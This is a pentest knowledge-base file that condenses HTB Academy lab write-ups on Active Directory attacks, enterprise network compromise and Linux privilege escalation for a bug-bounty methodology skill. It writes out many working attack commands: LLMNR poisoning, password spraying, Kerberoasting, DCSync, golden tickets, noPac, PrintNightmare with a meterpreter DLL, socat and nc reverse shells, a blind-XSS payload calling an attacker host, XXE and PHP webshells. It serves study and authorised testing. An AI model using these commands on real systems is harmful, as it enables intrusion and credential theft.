# HTB Academy — Active Directory, enterprise networks, privesc, pivoting, CrackMapExec

> Paraphrased source notes distilled 2026-12-15 from https://3bdo-fathi.github.io (mirror: `knowledge/3bdo-fathi/`). Part of skill `bb-hunt-methodology`; the Floor (`SYSTEM-PROMPT.md §1`) outranks every line here, and `SKILL.md §4` lists the standing overrides. Each `## Bucket summary` ends with the **floor flags** for this file — those items are reference-only. Techniques are leads for hypotheses, never evidence; prove on-target and pass the 8-gate.

## HTB Labs Part 12 — Active Directory Enumeration & Attacks
source: https://3bdo-fathi.github.io/posts/htb-academy-part-12-active-directory-enumeration-and-attacks/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-12-active-directory-enumeration-and-attacks.md
relevance: infra-internal
(Lab flags/passwords from the post deliberately omitted; they are lab-specific.)

### Topics (complete)
- External recon & enumeration principles: public-record/dork hunting for leaked strings (`intext:"HTB{" inurl:<domain>`), beware decoy hits
- Initial enumeration of the domain: nmap -A against DC to read LDAP commonName/DN; fping subnet sweep; nmap -sV for MSSQL version across alive hosts
- LLMNR/NBT-NS poisoning from Linux (Responder) + offline NetNTLMv2 cracking (hashcat 5600)
- LLMNR/NBT-NS poisoning from Windows (Inveigh PowerShell) ; stop with Stop-Inveigh (Ctrl+C only stops console)
- Enumerating & retrieving password policies: ldapsearch, enum4linux-ng, rpcclient, crackmapexec --pass-pol
- Password spraying: building a target user list (kerbrute userenum, ldapsearch, crackmapexec --users, RID/rpcclient)
- Internal password spraying from Linux (rpcclient loop, kerbrute passwordspray) and from Windows (DomainPasswordSpray)
- Credentialed enumeration from Linux: rpcclient queryuser by RID, crackmapexec --groups/--shares/--users
- Credentialed enumeration from Windows: SharpHound + BloodHound (Cypher queries), PowerView (Test-AdminAccess), Snaffler for readable config/secret files
- Living off the land: Get-MpComputerStatus, Get-LocalGroupMember, dsquery with LDAP matching-rule filters (disabled admin accounts' Description field)
- Kerberoasting from Linux (GetUserSPNs.py) and Windows (PowerView Get-DomainSPNTicket / Rubeus), hashcat 13100
- ACL abuse primer: DACL/ACE, GenericAll, GenericWrite, ForceChangePassword, WriteDacl
- ACL enumeration: Convert-NameToSid, Get-DomainObjectACL (-ResolveGUIDs), rightsGuid lookup in Extended-Rights
- ACL abuse tactics chain: ForceChangePassword -> group membership via GenericWrite -> targeted Kerberoast via fake SPN
- DCSync: replication rights, secretsdump.py -just-dc, mimikatz lsadump::dcsync, reversible-encryption accounts
- Privileged access: BloodHound CanPSRemote / SQLAdmin edges, mssqlclient.py -windows-auth, xp_cmdshell
- Bleeding-edge vulns: noPac (CVE-2021-42278 + CVE-2021-42287), PrintNightmare (CVE-2021-1675) via rogue SMB share DLL
- Miscellaneous misconfigurations: PASSWD_NOTREQD, AS-REP roasting (preauth not required)
- Domain trusts primer: Get-ADTrust / Get-DomainTrust, child vs forest transitive trust, direction
- Attacking domain trusts child->parent: ExtraSids / SID-history golden ticket (Rubeus golden from Windows; ticketer.py from Linux)
- Attacking domain trusts cross-forest: cross-forest Kerberoast (Rubeus /domain, GetUserSPNs.py -target-domain)
- Additional AD auditing: ADRecon, PingCastle
- Capstone 1: web shell (antak.aspx in /uploads) -> reverse shell -> PowerView Kerberoast -> crack -> PSDrive to C$ -> Ligolo pivot -> crackmapexec --lsa -> DCSync rights check -> secretsdump -> pass-the-hash smbclient.py
- Capstone 2: Responder foothold -> crack -> evil-winrm / Ligolo+RDP -> kerbrute spray -> SMB share crawl for connectionString -> mssqlclient -> PrintSpoofer -> local admin secretsdump -> Inveigh for second user -> GenericAll over Domain Admins -> evil-winrm DC -> krbtgt dump
- Defence/detection notes: Event 4769 (RC4 0x17), 4768 (preauth type 0), MS-DRSR from non-DC IPs

### Techniques, checks & commands
**Phase 0 – recon & discovery**
- Public dorking: `intext:"<marker>" inurl:<target-domain>` to find leaked tokens in public pages (check the actual page, search previews can mislead).
- Find AD NIC/subnet: `route -n`, `ifconfig <iface>` (second NIC such as ens224 = internal net).
- Live hosts: `fping -asgq <cidr> > alive_hosts.txt`.
- DC fingerprint: `nmap -A <dc-ip>` (LDAP banner shows commonName / domain); `nmap -p 1433 -sV -iL alive_hosts.txt | grep -B4 "Microsoft SQL Server 2019"`; broader `nmap <ip> -sV -p 1-4000` / `-p 1-7500`. DC with DNS (53) is the internal resolver: `nslookup <host.domain> <dc-ip>` from the foothold.

**Phase 1 – unauthenticated foothold**
- Poison name resolution: `sudo responder -I <iface>`; captured hashes also logged to `/usr/share/responder/logs/Responder-Session.log` (`grep <user> -B5` for source IP/time). Windows equivalent: `Import-Module .\Inveigh.ps1; Invoke-Inveigh -NBNS Y -LLMNR Y -HTTP Y -HTTPS Y -SMB Y -ConsoleOutput Y -FileOutput Y`; output file `Inveigh-NTLMv2.txt`; stop with `Stop-Inveigh`.
- Crack NetNTLMv2: `hashcat -m 5600 hash.txt rockyou.txt` (store whole `user::DOMAIN:challenge:hash:blob` line).
- Password policy (before spraying): `ldapsearch -h <dc> -x -b "DC=X,DC=LOCAL" -s sub "*" | grep -m1 -B10 pwdHistoryLength`; `enum4linux-ng -P <dc> -oA out`; `rpcclient -U "" -N <dc>` then `getdompwinfo`; `crackmapexec smb <dc> -u U -p P --pass-pol`.
- User list: `kerbrute userenum -d <domain> --dc <dc> list.txt` (clean: `| awk '{print $NF}' | cut -d '@' -f1 > valid_users.txt`); `ldapsearch ... "(&(objectclass=user))" | grep sAMAccountName: | cut -f2 -d" "`; authenticated: `crackmapexec smb <dc> -u U -p P --users | tee users.txt` then `awk '{print $5}' | cut -d '\' -f2`.
- Spray (one password, many users; check lockout threshold first): `for u in $(cat valid_users.txt); do rpcclient -U "$u%Welcome1" -c "getusername;quit" <dc> | grep Authority; done`; `kerbrute passwordspray -d <domain> --dc <dc> users.txt Welcome1`; Windows `Import-Module .\DomainPasswordSpray.ps1; Invoke-DomainPasswordSpray -Password Winter2022 -OutFile spray_success -ErrorAction SilentlyContinue`. Seasonal/Welcome1 style passwords are the hit pattern.

**Phase 2 – credentialed enumeration**
- Linux: `rpcclient -U "" -N <dc>` -> `queryuser <RID>` (RID hex<->dec); `crackmapexec smb <dc> -u U -p P --groups|--users|--shares|--lsa|--local-auth`; `smbclient -L //<host> -U "DOM\user"`, `get`/`use C$`; mount shares: `sudo mount -t cifs //<dc>/"Department Shares" imported_data -o username=U,password=P` then `find imported_data -type f | xargs grep -i connectionString`.
- BloodHound: `.\SharpHound.exe -c All --zipfilename X`; upload zip in GUI; Cypher: `MATCH (u:User) WHERE u.hasspn=true RETURN u` (kerberoastables); `MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group)) MATCH p2=(u1)-[:CanPSRemote*1..]->(c:Computer) RETURN p2`; same with `SQLAdmin`. Built-in: Analysis -> Kerberos Interaction -> List all Kerberoastable Accounts. GUI gives graph not counts (count manually or via Cypher COUNT).
- PowerView: `Test-AdminAccess`, `Get-DomainUser -SPN`, `Get-DomainUser -UACFilter PASSWD_NOTREQD`, `Get-DomainUser -PreauthNotRequired`, `Get-DomainObject -LDAPFilter "(servicePrincipalName=<spn>)"`, `Get-DomainGroup -Identity X | select memberof`, `Get-DomainGroupMember`, `Get-DomainTrust`, `Get-DomainSID`, `Get-DomainGroup -Domain D -Identity "Enterprise Admins" | select distinguishedname,objectsid`. Also `Get-ADTrust -Filter *`.
- Snaffler: `.\Snaffler.exe -d <domain> -s -v data` finds readable configs with creds (web.config connection strings). Run as another user without logon: `runas /netonly /user:DOMAIN\user powershell`.
- LOtL: `Get-MpComputerStatus | findstr AMProductVersion`; `Get-LocalGroupMember -Group Administrators`; `dsquery * -filter "(&(memberOf=CN=Domain Admins,CN=Users,DC=..,DC=..)(userAccountControl:1.2.840.113556.1.4.803:=2))" -attr Description` (disabled DA accounts; description fields often hold secrets).
- Reversible-encryption accounts: `Get-ADUser -Filter {userAccountControl -band 128} -Properties userAccountControl`.
- Auditing tools: `.\ADRecon.ps1`; `.\PingCastle.exe` (health check, open HTML report).

**Phase 3 – roasting**
- Kerberoast Linux: `GetUserSPNs.py -dc-ip <dc> DOMAIN/user [-request-user svc] [-outputfile f]`; any domain user can request TGS for any SPN account. Windows: `Get-DomainUser -Identity svc | Get-DomainSPNTicket -Format Hashcat`; Rubeus `.\Rubeus.exe kerberoast /user:svc /nowrap [/domain:other.forest]`. Crack `hashcat -m 13100 f rockyou.txt` (strip whitespace/newlines in the hash).
- AS-REP roast: `.\Rubeus.exe asreproast /user:u /nowrap /format:hashcat` -> `hashcat -m 18200`.
- Group membership of a roasted account reveals privilege (e.g. Account Operators): `ldapsearch -x -H ldap://<dc> -D "svc@DOMAIN" -w 'pw' -b "dc=..,dc=.." "(member=CN=svc,CN=Users,DC=..)" dn`.

**Phase 4 – ACL abuse chain**
- Find what a controlled principal can do: `$sid = Convert-NameToSid user; Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid}` (slow: 10-40 min; target specific group DN via `-Identity <DN>` to speed up). GUID lookup: `Get-ADObject -SearchBase "CN=Extended-Rights,$((Get-ADRootDSE).ConfigurationNamingContext)" -LDAPFilter "(rightsGuid=$guid)"` (User-Force-Change-Password = 00299570-246d-11d0-a768-00aa006e0529). Self-Membership = add self to group.
- Rights meaning: GenericAll (full: reset pw, change membership, targeted Kerberoast), GenericWrite (write non-protected attrs: set SPN on user, add members to group, RBCD on computer), ForceChangePassword, WriteDacl, Self-Membership.
- Chain: `$cred = New-Object PSCredential('DOM\user',(ConvertTo-SecureString 'pw' -AsPlainText -Force))`; `Set-DomainUserPassword -Identity victim -AccountPassword $newpw -Credential $cred -Verbose`; `Add-DomainGroupMember -Identity 'Help Desk Level 1' -Members 'me' -Credential $cred2 -Verbose`; targeted Kerberoast: `Set-DomainObject -Credential $cred2 -Identity target -SET @{serviceprincipalname='notahacker/LEGIT'} -Verbose` -> roast -> crack. Clean-up: remove fake SPN/group membership afterwards (state-changing; in real engagements document and revert).
- GenericAll over Domain Admins group -> `Add-DomainGroupMember -Identity "Domain Admins" -Members "DOM\me"` (run in `runas /netonly` shell) -> evil-winrm to DC.

**Phase 5 – DCSync / credential dumping**
- Required rights: DS-Replication-Get-Changes, -Get-Changes-All, -Get-Changes-In-Filtered-Set; verify with the ACL query for the account SID.
- Linux: `secretsdump.py -outputfile out -just-dc DOMAIN/user@<dc>` (cleartext for reversible-enc accounts in `*.ntds.cleartext`); single: `-just-dc-user DOMAIN/krbtgt` / `-just-dc-ntlm -just-dc-user bross`. Windows: `runas /netonly /user:DOM\user powershell` -> `mimikatz.exe` -> `lsadump::dcsync /domain:D /user:DOM\target`. Mimikatz can misbehave in odd shells; fall back to secretsdump over a pivot.
- Local secrets: `crackmapexec smb <ip> -u U -p P --lsa` (LSA secrets incl. cleartext service/autologon creds); `secretsdump.py admin:pw@<ip>`; add `--local-auth` for local accounts.
- Pass-the-hash: `smbclient.py DOMAIN/administrator@<dc> -hashes :<NT>` then `shares`, `use C$`, `get ...`. NT hashes of admins generally don't crack; use PtH.

**Phase 6 – lateral / privileged access**
- WinRM: `evil-winrm -i <ip> -u U -p P` (works when SMB/RPC are filtered from the attacker segment). RDP: `xfreerdp /v:<ip> /u:U /p:'pw' /dynamic-resolution` (quote passwords with `$`).
- MSSQL: `mssqlclient.py DOMAIN/user@<ip> -windows-auth`; `enable_xp_cmdshell`; `xp_cmdshell whoami`; run encoded PowerShell reverse shell via `xp_cmdshell powershell -e <b64>`.
- Local privesc on SQL service account with SeImpersonate: PrintSpoofer `.\PrintSpoofer.exe -i -c "cmd"` (here used `net user administrator <pw>` then evil-winrm); drop tools in `C:\Windows\Temp` (writable for service accounts).
- Share enumeration from PowerView: `Invoke-ShareFinder -ComputerName host`; map admin share: `New-PSDrive -Name X -PSProvider FileSystem -Root "\\host\C$" -Credential $cred`.
- Connectivity from restricted shell: `Test-NetConnection -ComputerName host -Port 445`, `Test-Connection`.

**Phase 7 – exploit-based escalation (reference)**
- noPac: `sudo python3 /opt/noPac/noPac.py DOMAIN/user:pw -dc-ip <dc> -dc-host <DCNAME> -shell --impersonate administrator -use-ldap` (CVE-2021-42278 sAMAccountName spoof + CVE-2021-42287 KDC PAC confusion; any domain user -> DA).
- PrintNightmare (CVE-2021-1675): `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=.. LPORT=.. -f dll > x.dll`; serve via samba share (`[shared_folder] path=.. readonly=no guest ok=yes inherit permission=yes`); `python3 CVE-2021-1675.py domain/user:pw@<dc> '\\<attacker>\share\x.dll'`; needs Print Spooler running on target.

**Phase 8 – trusts**
- Enumerate: `Get-ADTrust -Filter *`, `Get-DomainTrust`; fields ParentChild/IntraForest (child), ForestTransitive, Direction (BiDirectional).
- Child->parent ExtraSids: need (1) child krbtgt NT hash (`lsadump::dcsync /user:CHILD\krbtgt` or `secretsdump.py child/user@childdc -just-dc-user CHILD/krbtgt`), (2) child domain SID (`Get-DomainSID`, `lookupsid.py`, `rpcclient -c lsaquery`), (3) parent Enterprise Admins SID (RID 519: `Get-DomainGroup -Domain PARENT -Identity "Enterprise Admins"`, `lookupsid.py ... | grep -B12 "Enterprise Admins"`). Windows: `.\Rubeus.exe golden /rc4:<nt> /domain:<child fqdn> /sid:<child sid> /sids:<EA sid> /user:<fake> /ptt`; verify `klist`, `ls \\parent-dc\c$`. Linux: `ticketer.py -nthash <nt> -domain <child fqdn> -domain-sid <sid> -extra-sid <EA sid> <fake>`, `export KRB5CCNAME=<fake>.ccache`, `secretsdump.py <fake>@parent-dc -k -no-pass -just-dc-ntlm -just-dc-user bross`.
- Cross-forest Kerberoast (bidirectional forest trust): `Get-DomainUser -SPN -Domain OTHER.LOCAL`; `.\Rubeus.exe kerberoast /domain:OTHER.LOCAL /user:svc /nowrap`; Linux `GetUserSPNs.py -target-domain OTHER.LOCAL HOME.LOCAL/user [-request-user svc]`. Cracked creds often valid as DA in the other forest (password reuse); use `smbclient -L //dc03.other.local -U "OTHER\user"` to verify.

**Pivoting / tooling logistics (from capstones)**
- Ligolo-ng: on attacker `sudo ip tuntap add user $USER mode tun ligolo; sudo ip link set ligolo up; sudo ip route add <internal cidr> dev ligolo; ./proxy -selfcert` (listens :11601); on foothold `agent -connect <attacker>:11601 -ignore-cert` (`agent.exe` on Windows); in proxy CLI `session` -> pick -> `start`. Then scan/RDP/crackmapexec internal hosts directly.
- File transfer: `python3 -m http.server 8080` on attacker/foothold; target `iwr -uri http://ip:8080/f -outfile f` or `wget`; `Expand-Archive`. Large files fail through web-shell upload form (use HTTP server). PowerShell reverse shell one-liner via antak "Encode and Execute"; nc listener `nc -lnvp <port>`.
- Antak web shell (antak.aspx, creds-protected) found in `/uploads` of IIS host — webshell on Windows web server = initial foothold; second NIC reveals AD net (172.16.x).

**Detection (blue notes in post)**: 4769 RC4 (0x17) ticket requests = Kerberoast; 4768 preauth type 0 = AS-REP roast; MS-DRSR replication from non-DC IP = DCSync. Defence: gMSA, strip SeImpersonate, segment mgmt ports, SIEM.

### Maps to
- No web card (AD/infra). Closest global skills: `cloud-and-ad`, `ntlm-info`, `tech-infra-appliances`, `redteam-mindset`. Web-adjacent only: antak.aspx upload foothold -> `file-upload`; `xp_cmdshell` via MSSQL -> `command-injection` (context only).


## HTB Labs Part 13 — Attacking Enterprise Networks
source: https://3bdo-fathi.github.io/posts/htb-academy-part-13-attacking-enterprise-networks/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-13-attacking-enterprise-networks.md
relevance: infra-internal (external/web foothold stage = web-bb-support)
(Lab flags and lab credentials omitted.)

### Topics (complete)
- Setup: add `<ip> <vhost>` lines to /etc/hosts for each vhost ("initial configuration")
- External information gathering: full-port nmap with -A -oA, parsing .gnmap to spot unknown/non-standard service banners; DNS zone transfer (`dig axfr`); vhost discovery with ffuf
- Service enumeration: anonymous FTP login and file pull
- Web enumeration & exploitation (vhost-per-app): careers (IDOR), dev (HTTP verb tampering + upload bypass -> webshell), ir (WordPress wpscan enum + brute + theme/plugin webshell), status (SQLi via sqlmap request file), support (blind XSS -> admin cookie), tracking (HTML injection -> server-side XHR file read), gitlab (open registration + public projects), shopdev2 (default creds + XXE in checkout XML), monitoring (login brute with hydra + command injection in restricted web terminal)
- Initial access: restricted web "terminal" -> real request is ping.php; `%0a` newline injection, `${IFS}` for filtered spaces, socat reverse shell
- Post-exploitation: stabilise shell with socat PTY (or python pty), `adm` group -> `aureport --tty` leaks typed credentials, `sudo -l` openssl file-read (GTFOBins) -> root flag and root SSH key
- Internal information gathering / pivoting: route -n to find second NIC; sshuttle (TCP only; nmap needs -sT -Pn); Ligolo-ng v0.6.2 agent/proxy; ping sweep from the pivot; fping; nmap through tunnel
- NFS: showmount -e, mount export, read files
- Exploitation & priv-esc on Windows host: DotNetNuke admin SQL console -> xp_cmdshell; allowed-extension setting to upload aspx/asp webshell; PrintSpoofer + nc64 SYSTEM shell; reg save SAM/SECURITY/SYSTEM -> exfil through web file manager (rename to allowed extension) -> secretsdump.py LOCAL
- Lateral movement: PowerView ACL check for foothold user, RDP via Domain Users in Remote Desktop Users, ForceChangePassword on another user, mount "Department Shares" and grep for creds, Kerberoast all SPNs to CSV via web file manager, WinRM with found service creds
- Local privesc on Windows: unattend.xml (C:\panther) creds, installed-software enumeration from registry Uninstall keys, Sysax FTP Automation scheduled-task abuse (run as SYSTEM/admin)
- Inveigh on compromised host to catch another user's NetNTLMv2
- AD compromise: GenericWrite -> fake SPN -> Kerberoast; GenericAll on group whose ACL holds DCSync rights -> add self -> secretsdump -just-dc-ntlm -> evil-winrm -H
- Second internal network: ipconfig on DC reveals extra NIC; PowerShell ping sweep; double Ligolo pivot (proxy on first pivot, agent on DC, route both subnets on attacker)
- Post-exploitation: search shares for `PRIVATE KEY`, SSH to Linux mgmt host, `uname -r` -> Dirty Pipe (CVE-2022-0847) compile exploit -> root
- Defence blueprint / MITRE: T1021, T1090, T1078.002; ZTNA, east-west IDS, tiering

### Techniques, checks & commands
**External / recon**
- `sudo nmap --open <host> -p 1-10000 -A -oA <name>`; find odd banners: `egrep -v "^#|Status: Up" x.gnmap | cut -d' ' -f4- | tr ',' '\n' | sed -e 's/^[ \t]*//' | awk -F'/' '{print $7}' | grep -v "^$" | sort | uniq -c | sort -k1 -nr` (service-name column; unusual banner strings stand out).
- Zone transfer: `dig axfr <domain> @<ns-or-ip>`; records may expose internal hostnames/flag-like TXT.
- vhost brute: `ffuf -w /usr/share/seclists/Discovery/DNS/namelist.txt:FUZZ -u http://<domain>/ -H 'Host: FUZZ.<domain>' -fs <size of default response>`; each hit then goes in /etc/hosts.
- FTP: `ftp <ip>` as `anonymous` with blank password, `get` files.
- Content discovery: `gobuster dir -u http://dev.<domain> -w /usr/share/seclists/Discovery/Web-Content/common.txt -x .php -t 300`; caution: a 200 from the scanner may be 403 in the browser (header/verb/IP-dependent) — re-test in Burp Repeater.

**Web foothold stage (maps to web cards)**
- IDOR: after registering, the dashboard URL carries your numeric `id`; change to other small ints (needs an authenticated session) and the other user's data renders. One object proves it.
- HTTP verb tampering / header-trust: GET to /upload.php = 403; send `OPTIONS` to list accepted methods (GET, POST, PUT, TRACK, OPTIONS); replay with `TRACK` and read response headers — it echoed a trust header `X-Custom-IP-Authorization: 172.18.0.1` (proxy-added). Re-send with that header set to `127.0.0.1` -> upload page served. Pattern: the verb reveals the internal header, the header value grants access.
- Upload bypass: browser upload of `.php` rejected; turn Burp Intercept on and modify the multipart request (filename/content type) then fetch `/uploads/<file>?cmd=id`. Shell used `<?php system($_GET['cmd']); ?>`; URL-encode spaces (`%20`) in cmd. (For BB: prove with a benign marker file/`id`, no persistence.)
- WordPress: `sudo wpscan -e u -t 500 --url http://ir.<domain>` to enumerate users; `wpscan --url ... -P passwords.txt -U <user>`; admin theme/plugin editor to drop `system($_GET[0]);` webshell. 
- SQLi: capture request in Burp -> save to `sqli.txt` -> `sqlmap -r sqli.txt --dbms=mysql [--dbs | -D db --tables | -D db -T users --dump]`.
- Blind XSS in support-ticket form: Message field payload `'"><script src="http://<attacker>:4444/TESTING_THIS"></script>`; a `nc -lnvp 4444` hit proves the admin queue renders it. The post then served a script that sent `document.cookie` to a PHP collector and replayed the admin cookie (Floor: stop at the callback/marker; never harvest or reuse another user's session — treat as reference only). Firefox "first party isolation" setting can break cookie replay.
- HTML injection -> server-side file read: tracking-number field reflects input; `# test` proves markup rendering; then payload `<script>x=new XMLHttpRequest;x.onload=function(){document.write(this.responseText)};x.open("GET","file:///flag.txt");x.send();</script>` runs inside a server-side renderer (SSRF/LFR via headless render).
- GitLab: open self-registration -> Explore -> public projects (All) reveals internal repos/secrets.
- XXE: log in with default `admin:admin`; intercept checkout XML POST; replace body with `<!DOCTYPE userid [<!ENTITY xxetest SYSTEM "file:///flag.txt">]><root><subtotal>undefined</subtotal><userid>&xxetest;</userid></root>` — entity placed in a field the response reflects.
- Login brute: `hydra -l admin -P passwords.txt <host> http-post-form "/login.php:username=admin&password=^PASS^:Invalid Credentials!"` (failure string after last colon).
- Command injection in "terminal" app: UI command `connection_test` posts to ping.php with a hardcoded `ip=127.0.0.1` regardless of what you type — client ignores your input; edit the intercepted request in Repeater, then `ip=127.0.0.1%0als` (newline separator), spaces blocked (even `%20`) so use `${IFS}`: `127.0.0.1%0acat${IFS}<file>`; check tools with `127.0.0.1%0awhich${IFS}socat`; reverse shell `127.0.0.1%0asocat${IFS}TCP4:<ip>:4444${IFS}EXEC:bash`.
- Shell upgrade: attacker `socat file:`tty`,raw,echo=0 tcp-listen:4445`; victim `socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<ip>:4445`; fallback `python3 -c 'import pty; pty.spawn("/bin/bash")'`.

**Linux privesc / secrets**
- Member of `adm`: `aureport --tty | less` shows TTY-logged keystrokes incl. su/ssh passwords -> `su <user>`.
- `sudo -l` shows `/usr/bin/openssl` NOPASSWD: `LFILE=/root/.ssh/id_rsa; sudo openssl enc -in "$LFILE"` (quote the path); save key `chmod 600 id_rsa; ssh -i id_rsa root@host`.
- Kernel old (`uname -r` 5.10.0) -> Dirty Pipe CVE-2022-0847 (`gcc exploit-1.c -o exploit-1`) — reference-only for real engagements unless explicitly authorised.
- Shares/keys: search all file contents for `PRIVATE KEY`: `Get-ChildItem -Path "C:\Department Shares" -Recurse -Force | Select-String -Pattern "PRIVATE KEY" | Select-Object -ExpandProperty Path -Unique`; `chmod 600 *id_rsa`; `ssh -i key user@host` (other users may need password too).

**Pivoting**
- sshuttle: `sshuttle -r root@<dmz> 172.16.8.0/24 --ssh-cmd="ssh -i id_rsa"` — TCP only: no ping; nmap needs `-sT -Pn`. Ping sweep from the pivot: `for i in $(seq 254); do ping 172.16.8.$i -c1 -W1 & done | grep from`; Windows: `1..254 | % { $ip="172.16.9.$_"; if (ping -n 1 -w 200 $ip | Select-String "TTL=") {"$ip online"} }`.
- Ligolo-ng (use stable v0.6.2; 0.7-alpha buggy then): `scp -i id_rsa agent.gz root@pivot:/root`; `tar -xvf`, `chmod u+x agent`; attacker `sudo ip tuntap add user <u> mode tun ligolo; sudo ip link set ligolo up; sudo ip route add 172.16.8.0/24 dev ligolo; ./proxy -selfcert`; pivot `./agent -connect <attacker>:11601 -ignore-cert`; proxy CLI `session` -> `1` -> `start`; then `fping -asgq 172.16.8.0/24`, `nmap --open -iL alive_hosts.txt -sV -sT -p1-10000`.
- Double pivot: run a second proxy on the first pivot (`sudo ip tuntap add user root mode tun ligolo; ...ip route add 172.16.9.0/24 dev ligolo; ./proxy -selfcert`), agent on the dual-homed DC `.\agent\agent.exe -connect <pivot-ip>:11601 -ignore-cert`, `session`/`start`; then also `sudo ip route add 172.16.9.0/24 dev ligolo` on the attacker so traffic is chained. Opening a new WinRM session may kill the old one holding the agent.
- Transfer on internal hops: `python3 -m http.server 20000` on pivot; `iwr -uri http://172.16.8.120:20000/x -outfile x`; writable dir `C:\Windows\Temp`.
- NFS: `showmount -e <ip>`; `sudo mkdir -p DEV01; sudo mount -t nfs <ip>:/DEV01 DEV01; ls -la DEV01` (nlockmgr/2049 open = look for world-readable exports).

**Windows host stage**
- DotNetNuke admin: Settings -> SQL Console: `EXEC sp_configure 'show advanced options','1'; RECONFIGURE; EXEC sp_configure 'xp_cmdshell','1'; RECONFIGURE; xp_cmdshell 'whoami'`. Alternative RCE: Settings -> Security -> More -> More Security Settings -> Allowable File Extensions add `asp,aspx` (later `ps1`, `csv`), upload via /admin/file-management, Get URL, call with `cmd`. Web root C:\DotNetNuke\Portals\0 — files placed here are downloadable via the file manager (rename SAM/SYSTEM/SECURITY to `.png` to pass the extension filter).
- Reverse shell from isolated host: internal host cannot reach attacker -> send shell to pivot listener (`nc -lnvp 4444` on pivot, revshell PowerShell #3 Base64 via `xp_cmdshell powershell -e "<b64>"`).
- Priv-esc: `whoami /priv` (SeImpersonate) -> `.\PrintSpoofer64.exe -c ".\nc64.exe <pivot> 4445 -e cmd"` -> SYSTEM. Dump: `reg save HKLM\SAM .\SAM; reg save HKLM\SECURITY .\SECURITY; reg save HKLM\SYSTEM .\SYSTEM`; offline `secretsdump.py -system SYSTEM -security SECURITY -sam SAM LOCAL` (LSA secrets give domain user creds).
- Recon from SYSTEM: `Get-DomainObjectACL -ResolveGUIDs -Identity * | ?{$_.SecurityIdentifier -eq $sid}`; `Invoke-Command -ComputerName <host> -ScriptBlock { Get-LocalGroupMember -Group 'Remote Desktop Users' }` (Domain Users often present -> any domain user can RDP).
- Lateral: `xfreerdp /v:<ip> /u:<u> /p:<pw> /dynamic-resolution`; `Set-DomainUserPassword -Identity <u> -AccountPassword (ConvertTo-SecureString 'x' -AsPlainText -Force) -Verbose` (ForceChangePassword right); `crackmapexec smb <dc> -u U -p P --shares`; `grep -rl "<keyword>" ./imported_data` on mounted share for backup scripts with creds.
- Kerberoast all SPNs: `Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\spns.csv -NoTypeInformation` (drop into web root to download) -> `hashcat -m 13100`.
- Credential hunting on host: `Get-ChildItem C:\ -Recurse -Force -ErrorAction SilentlyContinue | Select-String -Pattern "password" -CaseSensitive:$false | Select-Object -ExpandProperty Path -Unique`; `C:\panther\unattend.xml`; `net user <u>` for RDP group.
- Installed apps: `Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select DisplayName,DisplayVersion,InstallLocation` (+ Wow6432Node); vulnerable "Sysax FTP Automation 6": add triggered task (folder monitor) running a .bat that does `net localgroup administrators <user> /add`, drop a file in the watched folder, re-logon (`shutdown /l`).
- Inveigh on the compromised host (admin PowerShell) to catch another user's NetNTLMv2 -> `hashcat -m 5600`.
- AD compromise: GenericWrite -> `Set-DomainObject -Credential $Cred -Identity ttimmons -SET @{serviceprincipalname='acmetesting/LEGIT'} -Verbose` -> `GetUserSPNs.py -dc-ip <dc> DOM/mssqladm -request-user ttimmons` -> crack; then GenericAll on a group that has DS-Replication rights -> add self -> `secretsdump.py user@<dc> -just-dc-ntlm | grep Administrator` -> `evil-winrm -i <dc> -u Administrator -H <NT>`.

### Maps to
- Web stage: `methodology/cards/vuln/403-and-401-bypasses.md`, `methodology/cards/vuln/command-injection.md`, `methodology/cards/vuln/file-upload.md`, `methodology/cards/vuln/idor.md`, `methodology/cards/vuln/xss-cross-site-scripting.md`, `methodology/cards/vuln/server-side-xss-dynamic-pdf.md`, `methodology/cards/vuln/xxe-xee-xml-external-entity.md`, `methodology/cards/vuln/sql-injection.md`, `methodology/cards/tool/sqlmap.md`, `methodology/cards/tech/wordpress.md`, `methodology/cards/tech/dotnetnuke-dnn.md`, `methodology/cards/recon/external-recon-methodology.md`; skills `idor`, `xss`, `xxe`, `file-upload`, `command-injection`, `web-fuzzing`, `subdomain`.
- Infra/AD/pivot portion: Output 1 only (`cloud-and-ad`, `redteam-mindset`).

## Bucket summary (htb-infra-b)
- posts covered: 2/2 (both read completely, all lines)
- new-card candidates: Ligolo-ng / sshuttle multi-hop pivoting (tool card for network pivoting, absent from web cards); Active Directory attack checklist (enumeration -> roast -> ACL abuse -> DCSync -> trusts) as an infra methodology doc, not a web card; Linux privesc primitives (adm group aureport --tty, sudo openssl read, Dirty Pipe) as infra cards if the KB ever covers internal work
- arsenal candidates: none (training-lab walkthroughs, textbook techniques)
- floor flags: Responder/Inveigh poisoning and password spraying (attacks real users; reference-only), noPac / PrintNightmare / Dirty Pipe / PrintSpoofer exploitation (privilege escalation exploits; reference-only), DCSync/golden ticket/ExtraSids (domain-wide credential dumping; reference-only), changing user passwords / adding self to Domain Admins / setting SPNs / scheduled-task admin add (state-changing; destructive per Floor), blind-XSS admin-cookie theft and replay (session theft; stop at callback), SAM/SYSTEM/NTDS dumping and credential reuse (Floor 3: report, never reuse), reverse shells/meterpreter DLL payload generation

---

## HTB Labs Part 5 - Linux Privilege Escalation
source: https://3bdo-fathi.github.io/posts/htb-academy-part-5-linux-privilege-escalation/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-5-linux-privilege-escalation.md
relevance: infra-internal
### Topics (complete)
- Linux privesc enumeration: grep for sensitive strings, installed package versions, credential hunting in wp-config.php
- Environment-based privesc: writable/non-default dir in PATH; restricted-shell escape via echo
- Permissions-based: SUID/SGID discovery (diffing against a baseline list), sudo -l abuse, privileged groups (adm -> /var/log)
- Capabilities (getcap, cap_setuid)
- Service-based: GNU screen 4.5.0 local exploit script; writable cron script
- Containers: lxc/lxd group privesc; Docker socket / docker group
- Logrotate (logrotten race exploit)
- NFS export enumeration (showmount)
- Kernel exploit (old Ubuntu 16.04 / 4.4.0-116)
- Shared libraries: LD_PRELOAD via sudo env_keep; shared-object hijacking (ldd/readelf); Python library hijacking
